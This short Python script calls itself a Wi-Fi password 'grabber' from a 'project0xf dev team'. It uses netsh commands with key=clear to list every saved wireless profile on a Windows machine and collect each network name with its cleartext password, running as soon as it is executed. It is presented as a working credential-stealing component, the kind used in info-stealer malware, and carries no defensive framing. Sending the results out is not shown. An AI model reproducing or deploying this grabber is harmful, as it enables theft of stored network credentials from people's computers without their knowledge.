#Note: Do not change any of this code or the grabber will not work. This grabber is brought to u by the project0xf dev team.

import subprocess
import re

def get_wifi_passwords():
    results = []
    
    try:
        output = subprocess.check_output(
            ['netsh', 'wlan', 'show', 'profiles'],
            shell=True,
            text=True,
            encoding='utf-8'
        )
        
        profile_names = re.findall(r"All User Profile\s*:\s*(.*)", output)
        
        for profile in profile_names:
            profile = profile.strip()
            
            try:
                password_output = subprocess.check_output(
                    ['netsh', 'wlan', 'show', 'profile', profile, 'key=clear'],
                    shell=True,
                    text=True,
                    encoding='utf-8'
                )
                
                password_match = re.search(r"Key Content\s*:\s*(.*)", password_output)
                password = password_match.group(1).strip() if password_match else "No password found"
                
                results.append({
                    'ssid': profile,
                    'password': password
                })
            except:
                results.append({
                    'ssid': profile,
                    'password': "Unable to retrieve"
                })
    except:
        pass
    
    return results

get_wifi_passwords()